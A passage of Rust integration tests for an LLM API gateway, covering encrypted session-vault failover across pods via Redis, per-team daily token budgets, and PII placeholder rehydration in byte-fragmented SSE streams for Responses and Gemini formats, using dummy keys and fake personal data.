            AuthKeyConfig {
                key: "unlim-k".to_string(),
                key_env: None,
                user: "u-unlim".to_string(),
                team: Some("unlimited".to_string()),
                role: "dev".to_string(),
                default_priority: Priority::Normal,
                max_tokens_cap: None,
                rpm_limit: None,
            },
        ];
        cfg.policy.teams.insert(
            "capped".to_string(),
            TeamPolicyConfig {
                daily_token_budget: Some(100), // Exactly 1 call (60+40=100), 2nd call -> 429!
                ..TeamPolicyConfig::default()
            },
        );
        cfg.policy.teams.insert(
            "unlimited".to_string(),
            TeamPolicyConfig {
                daily_token_budget: None,
                ..TeamPolicyConfig::default()
            },
        );
        cfg.ha = HaConfig {
            enabled: true,
            redis_addr: redis_addr.to_string(),
            redis_password: None,
            redis_password_env: None,
            master_key: Some("mp7-ha-master-key-32bytes-secret!".to_string()),
            master_key_env: None,
            key_prefix: "aegis-mp7".to_string(),
            timeout_ms: 500,
        };
        cfg.upstreams.insert(
            "basalt-local".to_string(),
            UpstreamConfig {
                base_url: format!("http://{llm_addr}"),
                models: vec!["gpt-4.1".to_string()],
                ..UpstreamConfig::default()
            },
        );
        cfg
    };

    let pod_a_l = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let pod_a_addr = pod_a_l.local_addr().unwrap();
    let admin_a_l = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let admin_a_addr = admin_a_l.local_addr().unwrap();
    let state_a = GatewayState::new(build_cfg(), pod_a_addr).unwrap();
    let d_a = build_data_router(Arc::clone(&state_a));
    let a_a = build_admin_router(Arc::clone(&state_a));
    tokio::spawn(async move {
        let _ = axum::serve(pod_a_l, d_a.into_make_service_with_connect_info::<SocketAddr>()).await;
    });
    tokio::spawn(async move {
        let _ = axum::serve(admin_a_l, a_a).await;
    });

    let pod_b_l = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let pod_b_addr = pod_b_l.local_addr().unwrap();
    let state_b = GatewayState::new(build_cfg(), pod_b_addr).unwrap();
    tokio::spawn(async move {
        let _ = axum::serve(
            pod_b_l,
            build_data_router(state_b).into_make_service_with_connect_info::<SocketAddr>(),
        )
        .await;
    });

    let client = reqwest::Client::new();

    // Turn 1 on Pod A (team `unlimited`) -> encrypts vault to Redis
    let t1: Value = client
        .post(format!("http://{pod_a_addr}/v1/responses"))
        .header("Authorization", "Bearer unlim-k")
        .header("X-Session-Id", "mp7-ha-sess")
        .json(&json!({"model": "gpt-4.1", "input": "DNI 12345678Z"}))
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    assert_eq!(t1.pointer("/output/0/content/0/text").unwrap(), "Turno 1 OK 12345678Z");

    // Verify Redis holds ONLY ciphertext (zero plaintext DNI or session ID)
    {
        let st = redis_store.lock().unwrap();
        assert_eq!(st.len(), 1);
        for (k, v) in st.iter() {
            assert!(!k.contains("mp7-ha-sess"));
            assert!(!String::from_utf8_lossy(v).contains("12345678Z"));
        }
    }

    // Turn 2 on Pod B (cold RAM) -> decrypts from Redis and rehydrates seamlessly!
    let t2: Value = client
        .post(format!("http://{pod_b_addr}/v1/responses"))
        .header("Authorization", "Bearer unlim-k")
        .header("X-Session-Id", "mp7-ha-sess")
        .json(&json!({"model": "gpt-4.1", "input": "Continuar"}))
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    assert_eq!(
        t2.pointer("/output/0/content/0/text").unwrap(),
        "Turno 2 Pod B 12345678Z"
    );

    // FinOps check on Pod A: `capped` passes 1st call (100/100) and gets 429 on 2nd call
    let c1 = client
        .post(format!("http://{pod_a_addr}/v1/responses"))
        .header("Authorization", "Bearer capped-k")
        .json(&json!({"model": "gpt-4.1", "input": "hola"}))
        .send()
        .await
        .unwrap();
    assert_eq!(c1.status(), StatusCode::OK);
    let c2 = client
        .post(format!("http://{pod_a_addr}/v1/responses"))
        .header("Authorization", "Bearer capped-k")
        .json(&json!({"model": "gpt-4.1", "input": "otra"}))
        .send()
        .await
        .unwrap();
    assert_eq!(c2.status(), StatusCode::TOO_MANY_REQUESTS);

    let usage: Value = client
        .get(format!("http://{admin_a_addr}/_admin/teams/usage"))
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    let unlim_toks = usage["teams"]
        .as_array()
        .unwrap()
        .iter()
        .find(|t| t["team"] == "unlimited")
        .unwrap()["tokens_used_today"]
        .as_u64()
        .unwrap();
    assert_eq!(unlim_toks, 100);
}

// ============================================================================
// MP8 — 1-Byte SSE Fragmentation & 1 MiB Line Cap Fuzzing on Responses & Gemini
// ============================================================================

#[test]
fn mp8_sse_1byte_utf8_fragmentation_and_1mib_cap_for_responses_and_gemini() {
    let policy = PolicyEngine::new(PolicyConfig::default());
    let entries = vec![
        (
            "<PERSON_1>".to_string(),
            Zeroizing::new("Sofía Méndez".to_string()),
        ),
        (
            "<DNI_1>".to_string(),
            Zeroizing::new("12345678Z".to_string()),
        ),
    ];

    // 1. ResponsesSsePipe 1-byte fragmentation with UTF-8 emoji & accents + 3 MiB unterminated line cap
    let resp_wire = concat!(
        "event: response.output_text.delta\r\n",
        "data: {\"type\":\"response.output_text.delta\",\"delta\":\"🏥 <PER\"}\r\n\r\n",
        "event: response.output_text.delta\r\n",
        "data: {\"type\":\"response.output_text.delta\",\"delta\":\"SON_1> DNI <DN\"}\r\n\r\n",
        "event: response.output_text.delta\r\n",
        "data: {\"type\":\"response.output_text.delta\",\"delta\":\"I_1>.\"}\r\n\r\n",
        "event: response.completed\r\n",
        "data: {\"type\":\"response.completed\",\"response\":{\"usage\":{\"input_tokens\":5,\"output_tokens\":7}}}\r\n\r\n",
    );
    let mut rpipe = ResponsesSsePipe::new(entries.clone(), true);
    let mut rout = Vec::new();
    for b in resp_wire.as_bytes() {
        rout.extend_from_slice(&rpipe.process_chunk(&[*b], &policy, "mp8-r", None).unwrap());
    }
    rout.extend_from_slice(&rpipe.finish());
    let rout_s = String::from_utf8(rout).expect("valid UTF-8");
    assert!(rout_s.contains("🏥 Sofía Méndez DNI 12345678Z.") || rpipe.rehydrated_capture == "🏥 Sofía Méndez DNI 12345678Z.");
    assert!(!rout_s.contains("<PERSON_1>") && !rout_s.contains("<DNI_1>"));

    // 3 MiB unterminated line cap on ResponsesSsePipe
    let big = vec![b'X'; 64 * 1024];
    for _ in 0..48 {
        let _ = rpipe.process_chunk(&big, &policy, "mp8-r", None).unwrap();
        assert!(rpipe.buffered_len() < MAX_SSE_LINE_BYTES);
    }

    // 2. GeminiSsePipe 1-byte fragmentation with UTF-8 emoji & accents + 3 MiB unterminated line cap
    let gem_wire = concat!(
        "data: {\"candidates\":[{\"content\":{\"role\":\"model\",\"parts\":[{\"text\":\"🏥 <PER\"}]}}]}\r\n\r\n",
        "data: {\"candidates\":[{\"content\":{\"role\":\"model\",\"parts\":[{\"text\":\"SON_1> DNI <DN\"}]}}]}\r\n\r\n",
        "data: {\"candidates\":[{\"content\":{\"role\":\"model\",\"parts\":[{\"text\":\"I_1>.\"}]},\"finishReason\":\"STOP\"}],\"usageMetadata\":{\"promptTokenCount\":9,\"candidatesTokenCount\":11}}\r\n\r\n",
    );
    let mut gpipe = GeminiSsePipe::new(entries, true);
    let mut gout = Vec::new();
    for b in gem_wire.as_bytes() {
        gout.extend_from_slice(&gpipe.process_chunk(&[*b], &policy, "mp8-g", None).unwrap());
    }
    gout.extend_from_slice(&gpipe.finish());
    let gout_s = String::from_utf8(gout).expect("valid UTF-8");
    assert_eq!(gpipe.rehydrated_capture, "🏥 Sofía Méndez DNI 12345678Z.");
    assert!(!gout_s.contains("<PERSON_1>") && !gout_s.contains("<DNI_1>"));

    for _ in 0..48 {
        let _ = gpipe.process_chunk(&big, &policy, "mp8-g", None).unwrap();
        assert!(gpipe.buffered_len() < MAX_SSE_LINE_BYTES);
    }
}
